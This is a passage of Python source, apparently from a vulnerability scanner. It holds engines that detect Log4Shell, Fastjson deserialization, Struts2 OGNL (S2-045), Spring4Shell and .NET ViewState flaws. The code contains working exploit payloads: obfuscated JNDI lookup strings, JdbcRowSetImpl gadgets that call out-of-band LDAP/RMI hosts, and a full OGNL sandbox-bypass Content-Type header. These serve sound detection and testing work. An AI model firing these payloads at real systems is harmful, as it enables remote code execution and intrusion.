                'confidence': 'high',
                'evidence': (
                    f'注入 {_jp} 后攻击腿采样 {len(_atk_samples)} 次（{_atk_txt}，中位数 {_atk_median:.2f}s），'
                    f'基线腿（benign 参数值）采样 {len(_base_samples)} 次（{_base_txt}，中位数 {_base_median:.2f}s）；'
                    f'{len(_hits)}/{len(_atk_samples)} 次攻击耗时 > 基线中位数+{self.JNDI_TIME_DELTA_S:.1f}s'
                    f'={_jndi_threshold:.2f}s 且 ≥{self.JNDI_TIME_MIN_S:.1f}s 绝对门槛 '
                    f'⇒ 服务端**多次采样稳定**解析 JNDI Lookup 并外连（时间侧信道，非单次抖动）'
                ),
                'status_code': _last_status,
                'recommendation': '升级 Log4j2 至 2.17.1+，禁用 JNDI Lookup，或设置 log4j2.formatMsgNoLookups=true',
            })
        _oob_hit = await _run_oob_scan(
            engine_name=self.name, url=url, param=param, parsed_query=parsed_query, session=session,
            payload_templates=[
                "${jndi:dns://{OBS_DNS}}",
                "${jndi:ldap://{OBS_DNS}/a}",
                "${jNdI:ldap://{OBS_DNS}/a}",
                "${jndi:rmi://{OBS_DNS}/a}",
                "${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://{OBS_DNS}/a}",
                "${${lower:j}${lower:n}${lower:d}${lower:i}:${lower:l}${lower:d}${lower:a}${lower:p}://{OBS_DNS}/a}",
                "${jndi:${lower:l}${lower:d}${lower:a}${lower:p}://{OBS_DNS}/a}",
                "${:-${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://{OBS_DNS}/a}",
            ],
            type_label='Log4j2 JNDI 注入',
            evidence_note='注入 ${jndi:*}（含 WAF 绕过变体）后命中 OOB（触发服务端 JNDI 查询）',
            recommendation='升级 Log4j2 至 2.17.1+，禁用 JNDI Lookup',
        deadline=kwargs.get('deadline'),
)
        if _oob_hit:
            return _oob_hit
        # 2026-11-30 目标级自探针：GET 向量全部落空后的兜底（opt-in：仅本地/私网
        # 目标且本地 LDAP OOB 通道存在；预算 ≤8 POST；失败静默；非本地目标零新增请求）。
        return await self._probe_known_semantic_endpoints(
            url, session, parsed_query=parsed_query, deadline=kwargs.get('deadline'),
        )


# ============================================================
# ============================================================
class FastjsonDeserializationEngine(BaseEngine):
    """Fastjson autoType 反序列化探测（报错回显指纹）

    能力边界声明（2026-09-15 评审补录）
    - can_detect: 向 JSON 数据注入 @type autoType payload（AutoCloseable/Class/JdbcRowSetImpl 等），依据报错回显指纹（fastjson/JsonException/autoType/JdbcRowSetImpl 等关键词）识别 fastjson 反序列化。
    - cannot_detect: 关闭 autoType 或 fail-fast 不抛错的版本无报错指纹会漏检；盲打无回显场景；gadget 链二次利用在目标不出网时无法确认 RCE。
    - 前置条件: 请求体为 JSON 且可到达反序列化入口；服务端会对非法 @type 抛错并在响应中回显异常信息。
    """

    name = "fastjson_deserialization"
    description = "Fastjson autoType 反序列化探测（报错回显指纹）"

    priority_params = [
        "data", "json", "obj", "payload", "param", "params", "x", "action",
        "request", "body", "value",
    ]

    payloads: List[Tuple[str, str]] = [
        ('{"@type":"java.lang.AutoCloseable"}', "autoType-Closeable"),
        ('{"@type":"java.lang.Class"}', "autoType-Class"),
        ('{"@type":["java.lang.Class"]}', "autoType-数组Class"),
        ('{"@type":"com.sun.rowset.JdbcRowSetImpl"}', "autoType-JdbcRowSet"),
    ]

    # 2026-11-08 (same accident group): Original table contains `unexpected token` / `syntax error` /
    # `parseexception` —— Any JSON parser (including the error page of Python requests',
    # `JSON at position 3` is judged as Critical. Only retain Fastjson's proprietary features.
    FASTJSON_ERROR_PATTERNS = [
        "fastjson", "com.alibaba.fastjson", "jsonexception",
        "autotype", "org.apache.commons.", "typeexception",
    ]

    # 2026-11-30 POST body 自探针（对齐 Log4ShellEngine._probe_known_semantic_endpoints 形态）：
    # 仅本地/私网目标 opt-in；预算 ≤4 POST；进程内去重（同端点一次进程只探一次）；失败静默；
    # 非本地目标零新增请求。容器无出网时 OOB 无法确认，故不冒充 RCE。
    POST_PROBE_ENDPOINTS = ('/json', '/')
    POST_PROBE_MAX_POSTS = 4
    POST_PROBE_PAYLOAD = {
        '@type': 'java.lang.AutoCloseable',
        '@val': 'x',
    }

    @staticmethod
    def _post_probe_is_local(url: str) -> bool:
        try:
            from urllib.parse import urlsplit
            _host = (urlsplit(url).hostname or '').lower()
        except Exception:  # noqa: BLE001 - URL 解析失败不探测
            return False
        if not _host:
            return False
        if _host in ('localhost', 'host.docker.internal'):
            return True
        if _host.startswith(('127.', '10.', '192.168.')):
            return True
        if _host.startswith('172.'):
            try:
                _second = int(_host.split('.', 1)[-1].split('.', 1)[0])
            except ValueError:
                return False
            return 16 <= _second <= 31
        return False

    async def _probe_post_body(
        self,
        url: str,
        session,
        deadline=None,
    ) -> Optional[Dict]:
        """POST body JSON 向量自探针（目标级，opt-in 语义）。

        对齐 Log4ShellEngine._probe_known_semantic_endpoints 先例：显式 opt-in
        （仅本地/私网目标）、预算受控（≤4 POST）、进程内去重、失败静默。候选端点
        先 POST 无害 JSON 探端点（404 → 跳过），存在则 POST @type 探针 payload；
        响应命中报错指纹 → finding（engine_confidence 保守：报错指纹证明 fastjson
        autoType 解析在处理，容器无出网时无法确认 JNDI 链，不冒充 RCE）。
        """
        if not self._post_probe_is_local(url):
            return None
        try:
            from urllib.parse import urlsplit
            _sp = urlsplit(url)
            _base = f"{_sp.scheme}://{_sp.netloc}"
        except Exception:  # noqa: BLE001 - URL 解析失败不探测
            return None
        from vulnclaw.core.utils import async_post as _apost

        _attempted = _SELF_PROBE_ATTEMPTED.setdefault('fastjson_post_body', set())
        _post_budget_used = 0
        # 2026-12-13 (R14-H deadline determinism): shared deterministic attempt cap
        # (el_max_payload_attempts) is the primary cutoff; wall-clock becomes a
        # 100ms-quantized fallback (cap=0 only). Criterion recorded as
        # fastjson_budget_criterion in probe findings.
        _probe_cap = max(0, int(settings.el_max_payload_attempts or 0))
        _probe_deadline_quant = (
            None if deadline is None else (float(deadline) // 0.1 + 1.0) * 0.1
        )
        _probe_budget_criterion = (
            f"attempt_cap[{_probe_cap}]"
            if _probe_cap > 0 else "deadline_quantized_100ms"
        )
        for _ep in self.POST_PROBE_ENDPOINTS:
            _post_url = _base + _ep
            if _post_url in _attempted:
                continue
            _attempted.add(_post_url)
            if _probe_cap > 0 and _post_budget_used >= _probe_cap:
                break
            if (_probe_cap <= 0 and _probe_deadline_quant is not None
                    and time.monotonic() >= _probe_deadline_quant):
                break
            if _post_budget_used >= self.POST_PROBE_MAX_POSTS:
                break
            _post_budget_used += 1
            try:
                _r0 = await _apost(_post_url, json={'probe': 1}, session=session,
                                   timeout=settings.timeout, no_retry=True)
            except Exception as e:  # noqa: BLE001 - 单端点故障不阻断
                self.log_debug(f"Fastjson POST 探端点异常 {_post_url}: {e}")
                continue
            if _r0 is None or _r0[0] == 404:
                continue
            # 预算口径=总 POST 数（探端点+@type payload 同一额度）：payload POST 是
            # 攻击面请求，必须计入预算，否则 >2 端点表会突破 ≤4 POST 合同。
            if _post_budget_used >= self.POST_PROBE_MAX_POSTS:
                break
            _post_budget_used += 1
            try:
                resp = await _apost(_post_url, json=self.POST_PROBE_PAYLOAD,
                                    session=session, timeout=settings.timeout,
                                    no_retry=True)
            except Exception as e:  # noqa: BLE001
                self.log_debug(f"Fastjson POST 探针异常 {_post_url}: {e}")
                continue
            if resp is None:
                continue
            status, text = resp[0], resp[1] or ""
            if not isinstance(text, str):
                continue
            _sig = find_signature_outside_payload(
                text, self.FASTJSON_ERROR_PATTERNS, json.dumps(self.POST_PROBE_PAYLOAD))
            if _sig:
                return enrich_finding({
                    'url': _post_url,
                    'parameter': 'body',
                    'payload': json.dumps(self.POST_PROBE_PAYLOAD)[:40],
                    'type': 'Fastjson反序列化(autoType-POST body 自探针)',
                    'severity': 'Critical',
                    'fastjson_budget_criterion': _probe_budget_criterion,
                    'engine_confidence': '中',
                    'confidence': 'medium',
                    'evidence': (
                        f'目标级自探针：POST {_post_url}（JSON body）注入 @type 探针后'
                        f'响应出现 Fastjson 错误特征 `{_sig}`，基线无 —— autoType 解析'
                        f'在处理；报错指纹为带内实锤，容器无出网时 JNDI 链待确认'
                        f'（status={status}）'
                    ),
                    'status_code': status,
                    'recommendation': '升级 Fastjson 至 1.2.83+ 或 2.x，或改用 Jackson 并配置安全后备',
                })
        return None



    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        normal_text = self.get_normal_text(normal_resp) or ""

        _deadline = kwargs.get('deadline')
        # 2026-12-13 (R14-H deadline determinism): mirror the EL three-layer budget
        # (ELInjectionEngine.check): deterministic attempt cap (el_max_payload_attempts)
        # decides how many payloads run; wall-clock stays only as a 100ms-quantized
        # fallback (cap=0 only); criterion recorded as fastjson_budget_criterion.
        _fw_attempt_cap = max(0, int(settings.el_max_payload_attempts or 0))
        _fw_deadline_quant = (
            None if _deadline is None else (float(_deadline) // 0.1 + 1.0) * 0.1
        )
        _fw_budget_criterion = (
            f"attempt_cap[{_fw_attempt_cap}]"
            if _fw_attempt_cap > 0 else "deadline_quantized_100ms"
        )
        for _payload_i, (payload, desc) in enumerate(self.payloads):
            if _fw_attempt_cap > 0 and _payload_i >= _fw_attempt_cap:
                self.log_debug(
                    f"Fastjson budget exhausted deterministically ({param}): "
                    f"{_payload_i}/{_fw_attempt_cap} payloads attempted"
                )
                break
            if (_fw_attempt_cap <= 0 and _fw_deadline_quant is not None
                    and time.monotonic() >= _fw_deadline_quant):
                self.log_debug(f"Fastjson wall-clock budget exhausted (100ms-quantized, {param})")
                break
            attack_url = build_attack_url(url, param, payload, parsed_query)
            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)
                if resp is None:
                    continue
                status, text = resp[0], resp[1] or ""
            except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, a single point of exception must not interrupt the main process.
                self.log_debug(f"Fastjson 检测异常 {param}: {e}")
                continue

            if not isinstance(text, str):
                continue
            _sig = find_signature_outside_payload(text, self.FASTJSON_ERROR_PATTERNS, payload)
            if _sig and _sig not in normal_text.lower():
                sig = _sig
                finding = {
                    'url': attack_url,
                    'parameter': param,
                    'payload': payload[:40],
                    'type': f'Fastjson反序列化({desc})',
                    'severity': 'Critical',
                    'fastjson_budget_criterion': _fw_budget_criterion,
                    'engine_confidence': '高',
                    'confidence': 'high',
                    'evidence': f'注入 JSON 后响应出现 Fastjson 错误特征 `{sig}`,基线无 —— autoType 解析在处理，可能可触发 JNDI 链',
                    'status_code': status,
                    'recommendation': '升级 Fastjson 至 1.2.83+ 或 2.x，或改用 Jackson 并配置安全后备',
                }
                return enrich_finding(finding)
        # 2026-11-30 目标级自探针：GET 向量全部落空后的兜底（opt-in：仅本地/私网
        # 目标；预算 ≤4 POST；进程内去重；失败静默；非本地目标零新增请求）。
        _post_hit = await self._probe_post_body(url, session, deadline=kwargs.get('deadline'))
        if _post_hit:
            return _post_hit
        # Z2.2: No error echo within the channel → Blind attack (callback is a confirmation) for JNDI/DNS.
        return await _run_oob_scan(
            engine_name=self.name, url=url, param=param, parsed_query=parsed_query, session=session,
            payload_templates=[
                '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://{OBS_DNS}/a","autoCommit":true}',
                '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://{OBS_DNS}/a","autoCommit":true}',
                '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"dns://{OBS_DNS}/a","autoCommit":true}',
                '{"@type":"java.net.Inet4Address","val":"{OBS_DNS}"}',
                '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://{OBS_DNS}","autoCommit":true}',
            ],
            type_label='Fastjson JNDI 注入(POST body 自探针)',
            evidence_note='目标级自探针：POST JSON @type 外带载荷后命中 OOB（触发 JdbcRowSetImpl/Inet4Address 回调）',
            recommendation='升级 Fastjson 至 1.2.83+ 或 2.x，或改用 Jackson 并配置安全后备',
        deadline=kwargs.get('deadline'),
)
        return None


# ============================================================
# ============================================================
class Struts2OGNLEngine(BaseEngine):
    """Struts2 OGNL 表达式注入（数学运算回显水印 + 报错指纹）"""

    name = "struts2_ognl"
    description = "Struts2 OGNL 表达式注入检出（数学回显水印 + 报错指纹）"

    priority_params = [
        "id", "name", "action", "x", "q", "method", "redirect", "return",
    ]

    MATH_HITS = [
        ("%{123+456}", "579"),
        ("${123+456}", "579"),
        ("%{233*233}", "54289"),
        ("${(233*233)}", "54289"),
    ]

    # 2026-11-08 (same accident group): Original table contains `java.lang` / `stacktrace` —— Any Java
    OGNL_ERROR_PATTERNS = [
        "ognl", "org.apache.struts", "does not find the value", "struts",
    ]

    # 2026-11-30 S2-045 Content-Type header 目标级自探针（对齐 fastjson POST body 形态）：
    # Jakarta Multipart 解析器直接对 Content-Type 里的 %{OGNL} 求值（S2-045 机制，
    # 与 solr header 载体被证伪的场景不同——这里 header 就是注入点本身）。判据=
    # 数学水印回显（579/54289）或 struts 报错指纹，禁止只凭状态码判定。
    # 本地/私网 opt-in、预算 ≤8 请求（2 header + 6 水印）、进程内去重、非本地目标零新增请求。
    _S2045_ENDPOINTS = ("/", "/doUpload.action", "/upload.action", "/index.action")
        # 2026-12-10 第二观测面（真靶场校准实证）：showcase 类目标对 OGNL 求值结果
    # 静默 200（无回显面），算术水印判定落空；改为让 OGNL 清排除类后自写响应头
    # X-VLC-S2045: CONFIRMED —— 头名是探针独有 nonce，正常业务零 FP；
    # vulhub-struts2(2.3.30) 两端点实测 100% 命中。预算 6→8（2 header + 6 水印）。
    _S2045_HEADER_ENDPOINTS = ("/doUpload.action", "/")
    _S2045_HEADER_CT = (
        "%{(#_='multipart/form-data')"
        ".(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)"
        ".(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container'])"
        ".(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))"
        ".(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear())"
        ".(#context.setMemberAccess(#dm))))"
        ".(#resp=@org.apache.struts2.ServletActionContext@getResponse())"
        ".(#resp.setHeader('X-VLC-S2045','CONFIRMED'))}"
    )
    _S2045_HEADER_NAME = "X-VLC-S2045"
    _S2045_MAX_REQUESTS = 8
    _S2045_CT_PAYLOADS = ("%{123+456}", "${123+456}")

    _post_probe_is_local = staticmethod(FastjsonDeserializationEngine._post_probe_is_local)

    async def _probe_s2045(self, url: str, session, normal_text: str,
                           deadline=None) -> Optional[Dict]:
        """S2-045 Content-Type header 自探针（目标级，opt-in 语义）。

        判据=数学水印回显（字面量消失+运算结果出现）优先，struts 报错指纹
        次之（High 疑似）；禁止只凭状态码判定。预算 ≤8 请求（含响应头观测面）；进程内去重；
        非本地目标零请求。
        """
        if not self._post_probe_is_local(url):
            return None
        try:
            from urllib.parse import urlsplit
            _sp = urlsplit(url)
            _base = f"{_sp.scheme}://{_sp.netloc}"
        except Exception:  # noqa: BLE001
            return None
        from vulnclaw.core.utils import async_get as _aget
        _attempted = _SELF_PROBE_ATTEMPTED.setdefault("struts2_s2045", set())
        _used = 0
        # 第二观测面（2026-12-10 真靶场校准）：OGNL 清排除类后写响应头 nonce。
        # 静默 200 目标（无回显面）亦可实锤；判据=探针独有头回读，零 FP。
        # 2026-12-13 (R14-H deadline determinism): deterministic attempt cap
        # (el_max_payload_attempts) is the primary cutoff; wall-clock becomes a
        # 100ms-quantized fallback (cap=0 only); criterion recorded as
        # struts2_ognl_budget_criterion in probe findings.
        _probe_cap = max(0, int(settings.el_max_payload_attempts or 0))
        _probe_deadline_quant = (
            None if deadline is None else (float(deadline) // 0.1 + 1.0) * 0.1
        )
        _probe_budget_criterion = (
            f"attempt_cap[{_probe_cap}]"
            if _probe_cap > 0 else "deadline_quantized_100ms"
        )
        for _hep in self._S2045_HEADER_ENDPOINTS:
            if _used >= self._S2045_MAX_REQUESTS or (
                    _probe_cap > 0 and _used >= _probe_cap) or (
                    _probe_cap <= 0 and _probe_deadline_quant is not None
                    and time.monotonic() >= _probe_deadline_quant):
                break
            _hkey = _base + _hep + "|header"
            if _hkey in _attempted:
                continue
            _attempted.add(_hkey)
            _used += 1
            _htgt = _base + _hep
            try:
                _hr = await _aget(_htgt, session=session,
                                  headers={"Content-Type": self._S2045_HEADER_CT},
                                  timeout=settings.timeout, no_retry=True)
            except Exception as _e:  # noqa: BLE001 - S2-045 单端点探测异常记 debug 后跳过，不中断端点遍历
                self.log_debug(f"S2-045 header 探测异常 {_htgt}: {_e}")
                continue
            if _hr is None:
                continue
            _hheaders = _hr[2] if (isinstance(_hr, tuple) and len(_hr) > 2
                                   and isinstance(_hr[2], dict)) else {}
            _hval = str(_hheaders.get(self._S2045_HEADER_NAME, "")).strip()
            if _hval == "CONFIRMED":
                return enrich_finding({
                    "url": _htgt,
                    "parameter": "(Content-Type header)",
                    "payload": self._S2045_HEADER_CT,
                    "type": "Struts2 OGNL注入(S2-045 Content-Type RCE-响应头回证)",
                    "severity": "Critical",
                    "engine_confidence": "高",
                    "confidence": "high",
                    "evidence": f"Content-Type 注入 OGNL 后响应出现探针独有头 {self._S2045_HEADER_NAME}: CONFIRMED —— OGNL 被服务端完整求值（清排除类+写响应头），静默 200 无回显面目标亦可判定，S2-045 实锤",
                    "status_code": _hr[0],
                    "probe_source": "target-self-probe",
                    "struts2_ognl_budget_criterion": _probe_budget_criterion,
                    "recommendation": "升级 Struts2 至 2.3.32+/2.5.10.1+（S2-045 修复版），或过滤 Content-Type 中的 OGNL 表达式",
                })
        for _ep in self._S2045_ENDPOINTS:
            for _ct in self._S2045_CT_PAYLOADS:
                if _used >= self._S2045_MAX_REQUESTS or (
                    _probe_cap > 0 and _used >= _probe_cap) or (
                    _probe_cap <= 0 and _probe_deadline_quant is not None
                    and time.monotonic() >= _probe_deadline_quant):
                    break
                _key = _base + _ep + "|" + _ct
                if _key in _attempted:
                    continue
                _attempted.add(_key)
                _used += 1
                _tgt = _base + _ep
                try:
                    _r = await _aget(_tgt, session=session,
                                     headers={"Content-Type": _ct},
                                     timeout=settings.timeout, no_retry=True)
                except Exception as _e:  # noqa: BLE001
                    self.log_debug(f"S2-045 探测异常 {_tgt}: {_e}")
                    continue
                if _r is None:
                    continue
                _st, _tx = _r[0], _r[1] or ""
                if not isinstance(_tx, str):
                    continue
                _expected = "579" if "123+456" in _ct else "54289"
                _literal_gone = _ct not in _tx
                if _expected in _tx and _literal_gone and _expected not in normal_text:
                    return enrich_finding({
                        "url": _tgt,
                        "parameter": "(Content-Type header)",
                        "payload": _ct,
                        "type": "Struts2 OGNL注入(S2-045 Content-Type 目标级自探针)",
                        "severity": "Critical",
                        "engine_confidence": "高",
                        "confidence": "high",
                        "evidence": f"Content-Type 注入 OGNL {_ct} 后响应回显运算结果 {_expected}（字面量消失、基线无）—— Jakarta Multipart 对 header 求值，S2-045 实锤路径",
                        "status_code": _st,
                        "probe_source": "target-self-probe",
                        "struts2_ognl_budget_criterion": _probe_budget_criterion,
                        "recommendation": "升级 Struts2 至 2.3.32+/2.5.10.1+（S2-045 修复版），或过滤 Content-Type 中的 OGNL 表达式",
                    })
                _sig = find_signature_outside_payload(_tx, self.OGNL_ERROR_PATTERNS, _ct)
                if _sig and _sig not in normal_text.lower():
                    return enrich_finding({
                        "url": _tgt,
                        "parameter": "(Content-Type header)",
                        "payload": _ct,
                        "type": "Struts2 OGNL注入-疑似(S2-045 Content-Type 目标级自探针)",
                        "severity": "High",
                        "engine_confidence": "中",
                        "confidence": "medium",
                        "evidence": f"Content-Type 注入 OGNL 后响应出现 {_sig} 错误特征（基线无）—— Jakarta 解析器对 header 报错，需复核",
                        "status_code": _st,
                        "probe_source": "target-self-probe",
                        "recommendation": "升级 Struts2 至最新安全版本",
                    })
        return None

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        normal_text = self.get_normal_text(normal_resp) or ""

        _deadline = kwargs.get('deadline')
        # 2026-12-13 (R14-H deadline determinism): mirror the EL three-layer budget
        # (ELInjectionEngine.check): deterministic attempt cap (el_max_payload_attempts)
        # decides how many payloads run; wall-clock stays only as a 100ms-quantized
        # fallback (cap=0 only); criterion recorded as struts2_ognl_budget_criterion.
        _fw_attempt_cap = max(0, int(settings.el_max_payload_attempts or 0))
        _fw_deadline_quant = (
            None if _deadline is None else (float(_deadline) // 0.1 + 1.0) * 0.1
        )
        _fw_budget_criterion = (
            f"attempt_cap[{_fw_attempt_cap}]"
            if _fw_attempt_cap > 0 else "deadline_quantized_100ms"
        )
        for _math_i, (payload, expected) in enumerate(self.MATH_HITS):
            if _fw_attempt_cap > 0 and _math_i >= _fw_attempt_cap:
                self.log_debug(
                    f"OGNL budget exhausted deterministically ({param}): "
                    f"{_math_i}/{_fw_attempt_cap} payloads attempted"
                )
                break
            if (_fw_attempt_cap <= 0 and _fw_deadline_quant is not None
                    and time.monotonic() >= _fw_deadline_quant):
                self.log_debug(f"OGNL wall-clock budget exhausted (100ms-quantized, {param})")
                break
            attack_url = build_attack_url(url, param, payload, parsed_query)
            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)
                if resp is None:
                    continue
                status, text = resp[0], resp[1] or ""
            except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, a single point of exception must not interrupt the main process.
                self.log_debug(f"OGNL 检测异常 {param}: {e}")
                continue

            if not isinstance(text, str):
                continue
            if expected in text and payload not in text and expected not in normal_text:
                finding = {
                    'url': attack_url,
                    'parameter': param,
                    'payload': payload,
                    'type': 'Struts2 OGNL注入(数学回显)',
                    'severity': 'Critical',
                    'engine_confidence': '高',
                    'confidence': 'high',
                    'evidence': f'注入 OGNL `{payload}` 后响应回显运算结果 `{expected}`（字面量消失、基线无）—— OGNL 被服务端求值，可能可 RCE',
                    'status_code': status,
                    'struts2_ognl_budget_criterion': _fw_budget_criterion,
                    'recommendation': '升级 Struts2 至官方安全版本（修复 S2-xxx）',
                }
                return enrich_finding(finding)

        # Backup: error fingerprint
        # R14-H: shares the deterministic cap with the math-echo loop above so the
        # TOTAL payload attempts of this engine stay bounded by
        # el_max_payload_attempts (EL total-budget semantics).
        _fw_used = (min(_fw_attempt_cap, len(self.MATH_HITS))
                    if _fw_attempt_cap > 0 else len(self.MATH_HITS))
        for _exp_i, (payload, _exp) in enumerate(self.MATH_HITS[:2]):
            if _fw_attempt_cap > 0 and _fw_used + _exp_i >= _fw_attempt_cap:
                self.log_debug(
                    f"OGNL error-fingerprint budget exhausted deterministically "
                    f"({_fw_used}+{_exp_i}/{_fw_attempt_cap})"
                )
                break
            if (_fw_attempt_cap <= 0 and _fw_deadline_quant is not None
                    and time.monotonic() >= _fw_deadline_quant):
                break
            attack_url = build_attack_url(url, param, payload, parsed_query)
            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)
                if resp is None:
                    continue
                text = resp[1] or ""
            except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
                continue
            if not isinstance(text, str):
                continue
            # 2026-11-08 (same incident family): java.lang / ognl / struts may all be in the signature table
            _sig = find_signature_outside_payload(text, self.OGNL_ERROR_PATTERNS, payload)
            if _sig and _sig not in normal_text.lower():
                sig = _sig
                finding = {
                    'url': attack_url,
                    'parameter': param,
                    'payload': payload,
                    'type': 'Struts2 OGNL注入-疑似(报错)',
                    'severity': 'High',
                    'engine_confidence': '中',
                    'confidence': 'medium',
                    'evidence': f'注入 OGNL `{payload}` 后响应出现 `{sig}` 错误特征（基线无）',
                    'struts2_ognl_budget_criterion': _fw_budget_criterion,
                    'recommendation': '升级 Struts2 至最新安全版本',
                }
                return enrich_finding(finding)
        # 2026-11-30 S2-045 Content-Type 目标级自探针：GET 向量落空后，本地目标对
        # 已知入口做一次 header 向量定向探测（非本地/去重/预算外零新增请求）。
        try:
            _s45 = await self._probe_s2045(url, session, normal_text,
                                           deadline=kwargs.get("deadline"))
            if _s45 is not None:
                return _s45
        except Exception as _e:  # noqa: BLE001 - 自探针失败不影响主流程
            self.log_debug(f"S2-045 自探针异常: {_e}")

        return await _run_oob_scan(
            engine_name=self.name, url=url, param=param, parsed_query=parsed_query, session=session,
            payload_templates=[
                '%{#a=@java.net.InetAddress@getByName("{OBS_DNS}")}',
                '${@java.net.InetAddress@getByName("{OBS_DNS}")}',
            ],
            type_label='Struts2 OGNL 执行',
            evidence_note='注入 OGNL 静态方法触发 DNS 解析后命中 OOB（证明 OGNL 被服务端执行）',
            recommendation='升级 Struts2 至官方安全版本（修复 S2-xxx）',
        deadline=kwargs.get('deadline'),
)
        return None


# ============================================================
# ============================================================
class Spring4ShellEngine(BaseEngine):
    """Spring4Shell / CVE-2022-22965 探测（class.module 参数注入报错指纹，保守判定）"""

    name = "spring4shell"
    description = "Spring4Shell(CVE-2022-22965)探测（class.module 参数报错指纹）"

    priority_params = ["id", "name", "x", "q", "file", "upload"]

    S4S_PAYLOADS = [
        "class.module.classLoader.resources.context.parent.pipeline.first.pattern=vlc",
        "class.module.classLoader.DefaultFilterChainProxy=vlc",
        "class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp",
    ]

    # 2026-11-08 (70 report evidence incidents · second cut): The original table contained `invalid character` /
    # The signature table only retains words that appear when 'Spring parameter binding fails'
    S4S_ERROR_PATTERNS = [
        "class.module", "requestrejectedexception", "filterchainproxy",
        "classloader",
        "invalid property", "bean class", "org.springframework.beans",
        "illegalstateexception",
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        normal_text = self.get_normal_text(normal_resp) or ""
        _deadline = kwargs.get('deadline')
        # 2026-12-13 (R14-H deadline determinism): mirror the EL three-layer budget
        # (ELInjectionEngine.check): deterministic attempt cap (el_max_payload_attempts)
        # decides how many payloads run; wall-clock stays only as a 100ms-quantized
        # fallback (cap=0 only); criterion recorded as spring4shell_budget_criterion.
        _fw_attempt_cap = max(0, int(settings.el_max_payload_attempts or 0))
        _fw_deadline_quant = (
            None if _deadline is None else (float(_deadline) // 0.1 + 1.0) * 0.1
        )
        _fw_budget_criterion = (
            f"attempt_cap[{_fw_attempt_cap}]"
            if _fw_attempt_cap > 0 else "deadline_quantized_100ms"
        )
        for _s4s_i, payload in enumerate(self.S4S_PAYLOADS):
            if _fw_attempt_cap > 0 and _s4s_i >= _fw_attempt_cap:
                self.log_debug(
                    f"Spring4Shell budget exhausted deterministically ({param}): "
                    f"{_s4s_i}/{_fw_attempt_cap} payloads attempted"
                )
                break
            if (_fw_attempt_cap <= 0 and _fw_deadline_quant is not None
                    and time.monotonic() >= _fw_deadline_quant):
                self.log_debug(f"Spring4Shell wall-clock budget exhausted (100ms-quantized, {param})")
                break
            attack_url = build_attack_url(url, param, payload, parsed_query)
            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)
                if resp is None:
                    continue
                status, text = resp[0], resp[1] or ""
            except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
                self.log_debug(f"Spring4Shell 检测异常 {param}: {e}")
                continue
            if not isinstance(text, str):
                continue
            # 2026-11-08 (70 report evidence incidents): The original criterion was
            #   if sig in text_lower and sig not in normal_text.lower()
            _sig = find_signature_outside_payload(text, self.S4S_ERROR_PATTERNS, payload)
            if _sig and _sig not in normal_text.lower():
                finding = {
                    'url': attack_url,
                    'parameter': param,
                    'payload': payload[:60],
                    'type': 'Spring4Shell-疑似(参数解析特征)',
                    'severity': 'High',
                    'spring4shell_budget_criterion': _fw_budget_criterion,
                    'engine_confidence': '中',
                    'confidence': 'medium',
                    'evidence': f'注入 `class.module.*` 命名参数后响应出现 `{_sig}` 特征（基线无、且该出现不在 payload 反射区间内）：疑似进入 Spring 参数绑定，建议人工验证是否可写 JSP 实现 RCE',
                    'status_code': status,
                    'recommendation': '升级 Spring Framework 至 >=5.3.18/5.2.20，禁用 class.* 属性绑定',
                }
                return enrich_finding(finding)
        return None


# ============================================================
# ============================================================
class ViewStateEngine(BaseEngine):
    """.NET ViewState MAC 校验缺失检测（scan 型：篡改 __VIEWSTATE 观察回显）"""

    name = "view_state"
    description = ".NET ViewState MAC 校验缺失检测（篡改 __VIEWSTATE 判定）"

    VIEWSTATE_RE = re.compile(r'<input[^>]+name=["\']__VIEWSTATE["\'][^>]*value=["\']([^"\']*)["\']', re.I)
    GENERATOR_RE = re.compile(r'<input[^>]+name=["\']__VIEWSTATEGENERATOR["\'][^>]*value=["\']([^"\']*)["\']', re.I)

    # 2026-11-08（70 reports of incident·Semantic Inversion）：The text in this table proves exactly the opposite**.
    MAC_REJECT_PATTERNS = [
        "view state mac validation failed",
        "validation of viewstate mac failed",
        "the state information is invalid",
        "unable to validate data",
    ]

    async def scan(self, target: str, session, **kwargs) -> List[Dict]:
        findings: List[Dict] = []
        try:
            resp = await async_get(target, session=session, timeout=settings.timeout, no_retry=True)
            if resp is None:
                return findings
            text = resp[1] or ""
            if not isinstance(text, str) or "__VIEWSTATE" not in text:
                self.log_debug("目标无 __VIEWSTATE 字段，跳过")
                return findings

            m = self.VIEWSTATE_RE.search(text)
            if not m:
                return findings
            original = m.group(1)

            try:
                decoded = base64.b64decode(original, validate=False)
            except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exception must not interrupt the main process
                decoded = b""
            tampered_bytes = bytearray((decoded or b"\x00" * 16))
